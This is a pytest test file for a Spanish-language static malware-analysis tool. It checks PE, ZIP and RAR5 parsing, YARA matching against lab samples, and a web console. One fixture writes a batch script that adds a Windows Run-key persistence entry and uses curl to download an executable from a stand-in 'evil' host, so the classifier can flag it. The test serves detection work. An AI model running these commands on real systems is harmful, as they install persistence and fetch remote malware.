from __future__ import annotations

import struct
import sys
import zipfile
import zlib
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts" / "dynamic"))

import static_analysis as stan  # noqa: E402


def test_detect_format_magic_and_extension(tmp_path):
    pe = tmp_path / "x.bin"
    pe.write_bytes(b"MZ" + b"\x00" * 100)
    assert stan.detect_format(pe, pe.read_bytes()) == "PE"
    z = tmp_path / "z.zip"
    with zipfile.ZipFile(z, "w") as archive:
        archive.writestr("a.txt", "hola")
    assert stan.detect_format(z, z.read_bytes()) == "ZIP"
    bat = tmp_path / "b.bat"
    bat.write_bytes(b"@echo off\r\n")
    assert stan.detect_format(bat, bat.read_bytes()) == "BAT"


def test_zip_analysis_lists_entries(tmp_path):
    z = tmp_path / "muestra.zip"
    with zipfile.ZipFile(z, "w") as archive:
        archive.writestr("payload.exe", b"MZ fake")
        archive.writestr("leame.txt", "texto")
    result = stan.analyze_file(z)
    assert result["available"] and result["format"] == "ZIP"
    assert result["count"] == 2
    names = {e["name"] for e in result["entries"]}
    assert names == {"payload.exe", "leame.txt"}


def rar_vint(value: int) -> bytes:
    out = bytearray()
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            out.append(byte | 0x80)
        else:
            out.append(byte)
            return bytes(out)


def rar_block(block_type: int, flags: int, fields: bytes = b"", extra: bytes = b"", data: bytes = b"") -> bytes:
    body = rar_vint(block_type) + rar_vint(flags)
    if flags & 1:
        body += rar_vint(len(extra))
    if flags & 2:
        body += rar_vint(len(data))
    body += fields + extra
    size = rar_vint(len(body))
    crc = zlib.crc32(size + body) & 0xFFFFFFFF
    return struct.pack("<I", crc) + size + body + data


def synthetic_rar5(name: str, payload: bytes, encrypted_metadata: bool = False) -> bytes:
    main = rar_block(1, 0, rar_vint(0))
    fields = (
        rar_vint(4) + rar_vint(len(payload)) + rar_vint(0x20)
        + struct.pack("<I", zlib.crc32(payload) & 0xFFFFFFFF)
        + rar_vint(0) + rar_vint(0) + rar_vint(len(name)) + name.encode()
    )
    extra = b""
    flags = 2
    if encrypted_metadata:
        enc_body = rar_vint(0) + rar_vint(1) + bytes([15]) + bytes(range(16)) + bytes(range(16, 32))
        extra = rar_vint(1 + len(enc_body)) + rar_vint(1) + enc_body
        flags |= 1
    file_block = rar_block(2, flags, fields, extra, payload)
    end = rar_block(5, 0, rar_vint(0))
    return b"Rar!\x1a\x07\x01\x00" + main + file_block + end


def test_rar5_parser_lists_synthetic_entry(tmp_path):
    payload = b"contenido pasivo de prueba"
    archive = tmp_path / "muestra.rar"
    archive.write_bytes(synthetic_rar5("payload.bin", payload, encrypted_metadata=True))
    result = stan.analyze_file(archive)
    assert result["available"] and result["format"] == "RAR"
    assert result["rar_version"] == 5 and result["end_seen"] is True
    assert result["count"] == 1 and result["encrypted_entries"] == 1
    entry = result["entries"][0]
    assert entry["name"] == "payload.bin"
    assert entry["size"] == len(payload) and entry["compressed"] == len(payload)
    assert entry["encrypted"] is True and entry["compression_method"] == 0


def test_rar5_real_beket_inventory():
    archive = ROOT / "malware_samples" / "pulsar_rat" / "beket.rar"
    result = stan.analyze_file(archive)
    assert result["format"] == "RAR" and result["count"] == 1
    assert result["entries"][0]["name"] == "appy.exe"
    assert result["entries"][0]["encrypted"] is False
    assert result["end_seen"] is True
    assert any(entry["name"] == "QO" for entry in result["service_entries"])


def test_rar5_encrypted_headers_are_not_decrypted():
    archive = ROOT / "malware_samples" / "systemsp" / "SystemSP.rar"
    result = stan.analyze_file(archive)
    assert result["format"] == "RAR"
    assert result["archive_encrypted"] is True
    assert result["entries"] == []
    assert "cabeceras cifradas" in result["parse_note"]


def test_mims_rar_inventory_when_derived_archive_exists():
    archive = ROOT / "derived" / "osint-git-20261221" / "triage-wave1" / "mims.rar"
    if not archive.exists():
        pytest.skip("mims.rar derivado no disponible en este checkout")
    result = stan.analyze_file(archive)
    assert result["count"] == 1 and result["encrypted_entries"] == 1
    entry = result["entries"][0]
    assert entry["name"] == "mims.bin"
    assert entry["size"] == 2_201_600
    assert entry["compressed"] == 2_199_376
    assert entry["crc32"] == "1b220c4f"


def test_script_classifier_flags(tmp_path):
    bat = tmp_path / "evil.bat"
    bat.write_text("@echo off\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d y\ncurl http://evil/x.exe -o x.exe\n", encoding="utf-8")
    result = stan.analyze_file(bat)
    flags = {f["name"] for f in result["script"]["flags"]}
    assert "persistencia" in flags
    assert "descarga" in flags
    benign = tmp_path / "notas.txt"
    benign.write_text("esto es solo texto sin capacidades\n", encoding="utf-8")
    result2 = stan.analyze_file(benign)
    assert result2["script"]["flags"] == []


def test_pe_analysis_real_artifact():
    import json
    reg = json.load(open(ROOT / "derived" / "lab" / "console" / "registry.json", encoding="utf-8"))
    artifact = next((a for a in reg["artifacts"] if (ROOT / a["path"]).exists() and a["type"] == "PE"), None)
    assert artifact, "sin PE local para test"
    result = stan.analyze_file(ROOT / artifact["path"])
    assert result["available"] and result["format"] == "PE"
    header = result["header"]
    assert header["machine"] in {"x86", "x64", "ARM", "ARM64"}
    assert header["sections_count"] >= 1
    assert result["sections"]
    assert all("entropy" in s for s in result["sections"])
    assert "warnings" in result and "yara" in result


def test_yara_scan_matches_reference_evidence():
    # control positivo: la propia regla TREZ referencia este archivo de evidencia
    ref = ROOT / "derived" / "lab" / "systemsp-neutralized" / "embedded_batch_full.txt"
    assert ref.exists(), "evidencia de referencia ausente"
    hits = stan.yara_scan(ref)
    rules = {h["rule"] for h in hits}
    assert "TREZ_SystemSP_EmbeddedBatch" in rules
    # los campos devueltos son los que consume la UI
    hit = next(h for h in hits if h["rule"] == "TREZ_SystemSP_EmbeddedBatch")
    assert hit["namespace"] and isinstance(hit["tags"], list)


def test_unavailable_or_huge_files(tmp_path):
    missing = stan.analyze_file(tmp_path / "nope.exe")
    assert missing["available"] is False
    big = tmp_path / "big.bin"
    big.write_bytes(b"\x00" * 1024)
    result = stan.analyze_file(big, max_bytes=100)
    assert result["available"] is False and "grande" in result["reason"]


def test_estatico_tab_renders_deep_analysis():
    import json
    import lab_console as console
    reg = json.load(open(ROOT / "derived" / "lab" / "console" / "registry.json", encoding="utf-8"))
    artifact = next((a for a in reg["artifacts"] if (ROOT / a["path"]).exists() and a["type"] == "PE"), None)
    client = console.app.test_client()
    response = client.get(f"/artefacto/{artifact['sha256']}?tab=estatico")
    assert response.status_code == 200
    assert "Análisis estático profundo".encode("utf-8") in response.data
    assert b"Cabecera PE" in response.data
